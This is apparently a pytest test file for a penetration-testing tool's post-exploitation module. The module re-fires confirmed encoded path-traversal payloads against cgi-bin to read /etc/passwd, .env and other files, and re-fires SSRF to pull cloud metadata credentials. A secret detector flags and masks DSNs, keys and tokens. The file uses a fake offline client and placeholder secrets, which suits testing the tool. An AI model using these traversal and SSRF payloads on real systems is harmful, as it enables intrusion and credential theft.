"""Attack-chain deepening: active vector refire (re-fire a CONFIRMED traversal /
SSRF to pull more files/metadata) + impact forensics + secret harvesting that
feeds the world model. No network — a tiny fake client answers per-URL."""
import pytest

from core import operator, world
from core.records import AttemptRec, StepRec


class _Resp:
    def __init__(self, status, text=""):
        self.status_code = status
        self.text = text


class _Client:
    """routes: {url_substring: (status, body)}; first substring match wins, else 404."""
    def __init__(self, routes):
        self.routes = routes

    def get(self, url):
        for sub, (status, body) in self.routes.items():
            if sub in url:
                return _Resp(status, body)
        return _Resp(404, "")


# -------------------------------------------------------------- world.secrets_in
def test_secrets_in_detects_and_masks():
    text = ('DB_URL=mysql://admin:s3cr3tpass@db:3306/app\n'
            'aws_secret_access_key = "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"\n'
            'GH=ghp_abcdefghij0123456789ABCDEFGHIJ\n'
            'credentials accepted: root:toor\n')
    labels = world.secrets_in(text)
    joined = " | ".join(labels)
    assert "mysql DSN credential" in joined
    assert "cloud secret access key" in joined
    assert "API token/JWT" in joined
    assert "credential pair" in joined
    # masked: the raw secret value never appears in the clear
    assert "s3cr3tpass" not in joined
    assert "wJalrXUtnFEMI" not in joined


def test_secrets_in_empty_on_benign():
    assert world.secrets_in("just a normal page with no secrets") == []
    assert world.secrets_in("") == []


# -------------------------------------------------------------- vector recovery
def test_confirmed_vector_url_takes_last_get_step():
    a = AttemptRec("encoded-traversal", "obj", [
        StepRec("request", "GET http://t/icons/.%2e/etc/passwd", "no", "try1"),
        StepRec("request", "GET http://t/cgi-bin/.%2e/%2e%2e/etc/passwd", "root:x:0:0:", "win"),
    ], True, 1.0, "root:x:0:0:")
    assert operator._confirmed_vector_url(a) == "http://t/cgi-bin/.%2e/%2e%2e/etc/passwd"


def test_confirmed_vector_url_none_without_http_step():
    a = AttemptRec("x", "obj", [StepRec("attack", "prompt text", "resp", "n")], True, 1.0, "")
    assert operator._confirmed_vector_url(a) is None


# -------------------------------------------------------------- traversal refire
WORKING = "http://t/cgi-bin/.%2e/%2e%2e/%2e%2e/etc/passwd"
PREFIX = "http://t/cgi-bin/.%2e/%2e%2e/%2e%2e/"


def test_refire_traversal_reads_files_and_flags_secrets():
    http = _Client({
        PREFIX + "dagger-nope": (404, ""),
        PREFIX + "etc/hosts": (200, "127.0.0.1 localhost\n"),
        PREFIX + "var/www/html/.env": (200, "DB=mysql://admin:p4ss@db:3306/app\nAPP=1\n"),
    })
    out = operator._refire_traversal(http, WORKING)
    assert len(out) == 2
    # the .env read must be critical (exposes a DSN) and name the exposure
    env = [a for a in out if ".env" in a.evidence][0]
    assert env.findings[0]["severity"] == "critical"
    assert "exposes" in env.evidence
    # the file content is carried in the step so the world model can chain-harvest
    assert "mysql://admin" in env.steps[0].response
    # a plain file (no secret) is high, not critical
    hosts = [a for a in out if "/etc/hosts" in a.evidence][0]
    assert hosts.findings[0]["severity"] == "high"


def test_refire_traversal_no_fp_when_server_returns_200_for_everything():
    # An unreliable server answers 200 with the SAME body for a bogus path and for
    # every file → nothing is a real read, so nothing is flagged.
    http = _Client({PREFIX: (200, "FALLBACK PAGE")})
    assert operator._refire_traversal(http, WORKING) == []


def test_refire_traversal_bad_working_url():
    assert operator._refire_traversal(_Client({}), "http://t/no-passwd-here") == []


# -------------------------------------------------------------------- SSRF refire
def test_refire_ssrf_pulls_metadata_credentials():
    creds = ('{"AccessKeyId":"AKIAIOSFODNN7EXAMPLE",'
             '"SecretAccessKey":"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"}')
    http = _Client({"security-credentials": (200, creds)})
    working = "http://t/fetch?url=http%3A%2F%2F127.0.0.1%3A9010%2Flatest"
    out = operator._refire_ssrf(http, working)
    assert out, "expected at least one metadata finding"
    assert out[0].findings[0]["severity"] == "critical"
    assert "AKIA" in out[0].steps[0].response


def test_refire_ssrf_no_param_no_action():
    assert operator._refire_ssrf(_Client({}), "http://t/static/page.html") == []


# ---------------------------------------------------- dispatcher + tier gate
def test_postexploit_harvest_gated_off_below_exploit(monkeypatch):
    import core.policy as policy
    monkeypatch.setattr(policy, "allowed", lambda *a, **k: False)
    att = AttemptRec("encoded-traversal", "obj",
                     [StepRec("request", f"GET {WORKING}", "root:x:0:0:", "w")], True, 1.0, "")
    assert operator._postexploit_harvest("http://t", [att], False) == []


def test_postexploit_harvest_dispatches_traversal(monkeypatch):
    import core.policy as policy
    monkeypatch.setattr(policy, "allowed", lambda *a, **k: True)
    http = _Client({PREFIX + "dagger-nope": (404, ""),
                    PREFIX + "var/www/html/.env": (200, "X=redis://u:pw@cache:6379/0\n")})
    monkeypatch.setattr(operator.access, "client", lambda *a, **k: http)
    att = AttemptRec("encoded-traversal", "obj",
                     [StepRec("request", f"GET {WORKING}", "root:x:0:0:", "w")], True, 1.0, "")
    out = operator._postexploit_harvest("http://t", [att], False)
    assert len(out) == 1
    assert out[0].findings[0]["severity"] == "critical"


def test_postexploit_harvest_skips_unconfirmed(monkeypatch):
    import core.policy as policy
    monkeypatch.setattr(policy, "allowed", lambda *a, **k: True)
    monkeypatch.setattr(operator.access, "client", lambda *a, **k: _Client({}))
    att = AttemptRec("encoded-traversal", "obj",
                     [StepRec("request", f"GET {WORKING}", "blocked", "x")], False, 0.0, "")
    assert operator._postexploit_harvest("http://t", [att], False) == []
